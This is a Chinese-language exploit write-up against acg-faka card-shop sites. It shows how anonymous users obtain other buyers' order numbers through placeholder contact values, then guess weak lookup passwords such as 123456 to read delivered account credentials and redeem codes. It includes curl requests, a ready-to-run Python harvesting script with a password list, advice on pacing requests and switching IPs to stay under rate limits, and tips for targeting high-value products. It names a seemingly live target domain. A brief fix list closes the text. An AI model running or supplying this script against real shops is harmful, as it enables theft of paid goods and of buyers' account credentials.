# acg-faka 查单密码弱口令 → 取走他人已支付订单的兑换凭证

## 0. 一句话
发卡站的「查单密码」由买家下单时自选，服务端只卡长度 ≥6（`Order.php` 下单侧 `mb_strlen>=6`），无复杂度、无黑名单、无锁定。
`/user/api/index/secret` 免登录、只认 `tradeNo + password`，于是 `123456` 一个候选就能把「已支付且设了查单密码」的那批订单的 `secret` 全部变回可读 → 直接取货。
本站在 73 个设了查单密码的已支付订单中，单候选 `123456` 命中 16 单（21.9%）。

> 与既有结论的关系：
> - 「`/user/api/index/query` 占位 contact 直接回吐 secret」见 id=1129 —— 那条对 `password:true` 的单明确写「放弃该单」，本文正是接手这批发卡站里最贵的订单。
> - 「`secret` 属设计如此、不判 critical」见 id=150 —— 那条的前提是「查单密码强校验 + trade_no 10^18 不可枚举」，本文证明**密码本身是弱凭据**，前提不成立。

## 1. 前置条件（缺一不可）
1. 目标是 acg-faka 系发卡站：Cookie `ACG-SHOP`，路由 `/user/api/<Controller>/<action>`（驼峰：`commodity` / `query` / `secret` / `stock`），查单页 `/user/index/query`。
2. `/user/api/index/query` 可用（不带 captcha 也返回数据；带 captcha 的站四种变体先测一遍，见 id=1129 §3）。
3. 站内存在买家把联系方式填成占位值（`123456` / `13800138000` / `1234567890` …）的订单 —— 这是拿 trade_no 的入口。
4. 目标单 `status=1`（已支付）且 `password:true`（设了查单密码，`secret` 在 query 出口被 unset）。
5. 目标单的查单密码在候选字典内。买家自选口令，实测最高频是 `123456`。

## 2. 第一步：拿 trade_no 并筛出「设了查单密码」的单
```http
POST /user/api/index/query HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded

keywords=123456&page=1&limit=100
```
```bash
curl -s --noproxy '*' -X POST https://TARGET/user/api/index/query \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'keywords=123456&page=1&limit=100' -o q_123456.json

# 只留：已支付 + 设了查单密码（password 是布尔 true，不是哈希）
jq -r '.data.list[] | select(.status==1 and .password==true)
       | [.trade_no,.commodity_id,.amount,.contact,.pay_time] | @tsv' q_123456.json \
  | sort -u > pw_orders.tsv
wc -l pw_orders.tsv
```
响应形态（脱敏）：
```json
{"code":200,"data":{"total":54,"list":[
 {"id":1234,"trade_no":"365261021120853184","status":1,"password":true,
  "contact":"123456","commodity_id":442,"amount":88.00,"pay_time":"2026-11-08 12:33:01"}
]}}
```
- `password:true` = 该单设了查单密码，`secret` 已被剥离（源码出口：`if (!empty($item['password'])) { $item['password']=true; unset($item['secret']); }`）。
- `status=0` 的单没有 secret，别浪费额度。
- 想提高命中质量：按 `commodity_id` 只挑卖账号/兑换码的 SKU（如 GPT Plus、Claude Pro、各类会员），按 `amount` 降序优先。

## 3. 第二步：对每单试弱口令
```http
POST /user/api/index/secret HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded
Referer: https://TARGET/user/index/query

tradeNo=365261021120853184&password=123456
```
```bash
curl -s --noproxy '*' -X POST https://TARGET/user/api/index/secret \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'Referer: https://TARGET/user/index/query' \
  --data 'tradeNo=365261021120853184&password=123456'
```
命中（脱敏）：
```json
{"code":200,"data":{"secret":"<REDACTED_EMAIL> | <REDACTED_PASSWORD>","widget":null,"leave_message":null}}
```
`data.secret` 就是交付文本原文，两种常见形态：
- `邮箱 | 邮箱密码`（或 `邮箱 ----密码 ----恢复码`）
- 兑换码串：`<BRAND>-XXXX-XXXX-XXXX` / `<BRAND>-XXXXXXXXXX`

阴性对照（必做，否则判据站不住）：
```bash
curl -s --noproxy '*' -X POST https://TARGET/user/api/index/secret \
  --data 'tradeNo=365261021120853184&password=000000'   # → {"code":0,"msg":"密码错误"}
curl -s --noproxy '*' -X POST https://TARGET/user/api/index/secret \
  --data 'tradeNo[]=365261021120853184'                 # → {"code":0,"msg":"未查询到相关信息"}
```

## 4. 批量脚本（限流感知，可直接改 TARGET 跑）
```python
#!/usr/bin/env python3
# acg_faka_pw_harvest.py  TARGET=https://gpt918.com（示例，换成目标域）
import json, sys, time, csv, requests

BASE = (sys.argv[1] if len(sys.argv) > 1 else "https://TARGET").rstrip("/")
S = requests.Session()
S.trust_env = False
S.headers.update({"User-Agent": "Mozilla/5.0", "Referer": BASE + "/user/index/query"})

CONTACTS = ["123456", "13800138000", "1234567890", "111111"]
# 下单侧只要求 mb_strlen>=6，所以候选必须 >=6 位；按实测命中率排序
PWS = ["123456", "000000", "888888", "111111", "666666",
       "12345678", "123456789", "abc123", "123123", "a123456"]

def q(keyword, page=1, limit=100):
    r = S.post(BASE + "/user/api/index/query",
               data={"keywords": keyword, "page": page, "limit": limit}, timeout=20)
    return r.json()

def secret(trade_no, pw):
    r = S.post(BASE + "/user/api/index/secret",
               data={"tradeNo": trade_no, "password": pw}, timeout=20)
    return r.json()

# 1) 收集「已支付 + 有查单密码」的订单
orders = {}
for c in CONTACTS:
    for page in range(1, 6):
        try:
            j = q(c, page)
        except Exception as e:
            print("query err", c, page, e); break
        lst = ((j.get("data") or {}).get("list")) or []
        if not lst: break
        for it in lst:
            if it.get("status") == 1 and it.get("password") is True:
                orders[it["trade_no"]] = it
        total = (j.get("data") or {}).get("total") or 0
        if page * 100 >= total: break
        time.sleep(3)
    time.sleep(3)
print("password-protected paid orders:", len(orders))

# 2) 逐单试口令；单订单 10 分钟 20 次、单 IP 40 次/600s
hits, tried = [], 0
for tn, meta in orders.items():
    for pw in PWS:
        if tried and tried % 30 == 0:
            time.sleep(20)          # 粗略保住 secret:ip 40/600s 的桶
        tried += 1
        try:
            j = secret(tn, pw)
        except Exception as e:
            print("secret err", tn, e); break
        code = j.get("code")
        if code == 200 and (j.get("data") or {}).get("secret"):
            hits.append({"trade_no": tn, "password": pw,
                         "commodity_id": meta.get("commodity_id"),
                         "amount": meta.get("amount"),
                         "contact": meta.get("contact"),
                         "secret": j["data"]["secret"]})
            print("[HIT]", tn, pw, repr(j["data"]["secret"])[:80])
            break
        if j.get("msg") == "密码错误":
            continue                 # 弱口令没中，换下一个候选
        print("[?]", tn, pw, j)      # 限流/未支付等，停下看原因
        break

with open("pw_hits.tsv", "w", newline="", encoding="utf-8") as f:
    w = csv.DictWriter(f, fieldnames=["trade_no","password","commodity_id",
                                      "amount","contact","secret"], delimiter="\t")
    w.writeheader(); w.writerows(hits)
print("hits:", len(hits), "/", len(orders))
```

## 5. 限流与额度（决定「试几个」）
| 桶 | 阈值 | 含义 |
|---|---|---|
| `secret:ip` | 40 次 / 600s / IP | 整个 IP 的总预算，跨订单共享 |
| `secret:no:{tradeNo}` | 20 次 / 600s / 单号 | 单个订单最多试 20 个口令 |
| `secret:no:{tradeNo}:{ip}` | 8 次 / 600s | 部分版本另有更细的桶 |

结论：**每单先只打 1 个最可能的（123456），命中率最高、成本最低**；首轮没中再按 000000→888888→111111→666666 补，单订单别超 19 次；单 IP 每 10 分钟最多 40 次，几百单就分窗口慢慢跑，或换出口。

## 6. 判据表
| 观察 | 结论 |
|---|---|
| `code:200` + `data.secret` 非空 | 猜中查单密码，拿到他人已支付订单交付凭证（取货成立） |
| `code:0` + `msg":"密码错误"` | 口令不对，换候选；同时反证接口确实在校验口令 |
| `code:0` + `msg":"未查询到相关信息"` | trade_no 不存在 / 参数名写错（是 `tradeNo`，不是 `trade_no`/`orderId`） |
| `code:0` + `msg":"订单还未支付"` | `status!=1`，无 secret 可取 |
| `code:0` + `msg` 含「请求过于频繁」 | 撞限流，等 600s，别加大频率 |
| 同单任意口令都 200 返回 secret | 该单没设查单密码，是 id=1129 那条路，不属于本文 |
| `keywords=000000` → `total=0` | query 是精确匹配（阴性对照），排除全表回吐 |

## 7. 源码依据
- `app/Controller/User/Api/Index.php::secret()`（3.6.0 约 607–630 行）：
  ```php
  $tradeNo  = trim((string)$this->request->post("tradeNo"));
  $password = (string)$this->request->post("password");
  Throttle::tooMany("secret:ip:{$ip}", 40, 600);
  Throttle::tooMany("secret:no:{$tradeNo}:{$ip}", 8, 600);
  Throttle::tooMany("secret:no:{$tradeNo}", 20, 600);
  $order = Order::where("trade_no", $tradeNo)->first();   // 无 where('user_id') 归属校验
  if (!$order) throw new JSONException("未查询到相关信息");
  if (!empty($order->password)) {                          // 只有设了密码才校验
      if (!hash_equals($order->password, $password) && !hash_equals($order->password, $legacyPassword))
          throw new JSONException("密码错误");
  }
  if ($order->status != 1) throw new JSONException("订单还未支付");
  return $this->json(['secret' => $order->secret, ...]);
  ```
  要点：**无失败计数/无锁定**，只有粗粒度时间窗限流；口令比对是 `hash_equals`，但被比对的值由买家自选。
- `app/Controller/User/Api/Order.php`（约 746 行）下单侧：只校验 `mb_strlen($password) >= 6`，无复杂度/黑名单/弱口令拒绝。

## 8. 失败时的常见原因
1. **参数名**：`tradeNo`（驼峰）。写 `trade_no` / `tradeno` / `orderId` 一律回「未查询到相关信息」，别误判接口无害。
2. **候选长度**：下单侧强制 ≥6 位，`12345`、`888` 这类 5 位以下候选命中率为 0。
3. **query 被 captcha 挡**：先做四变体测试（不带 / `0000` / `0` / 空），全回「验证码错误」说明本站 query 叠加了服务端校验；此时单号来源改走 Wayback 归档的 Epay 回跳（见 id=1128）、订单确认页截图、客服工单等。
4. **订单号不可枚举**：18 位纯数字，10^18，爆破没有意义；必须先从 query / 归档 / 泄露面拿单号。
5. **代理污染**：本机存在 `HTTP(S)_PROXY` 时判定会失真（代理页冒充 200），全程 `curl --noproxy '*'` 或 `requests` 里 `trust_env=False`。
6. **把「自己的单」当漏洞**：必须用匿名请求 + 从占位 contact 拿到的、与自己无关的 `trade_no`，并附错误口令的阴性对照。
7. **限流误判**：`secret:no:{tradeNo}` 打满后连正确口令也回「请求过于频繁」，等 600s 再试，别据此判「密码不对」。

## 9. 影响与修复方向
- 影响：匿名批量读取他人已支付订单的交付凭证明文（ChatGPT 类账号「邮箱+密码」、各类会员兑换码），等价于免支付取货。本类站点单条订单单价几十到数百元，批量命中直接构成库存流失。
- 修复：① 查单密码强制复杂度 + 弱口令黑名单（拒绝 123456/000000/连续数字）；② 加订单级失败锁定（≥5 次锁 30 分钟）并记审计；③ `secret` 接口绑定登录态 owner 或一次性签名链接；④ `query` 对 contact 做归属校验并在服务端强制图形验证码。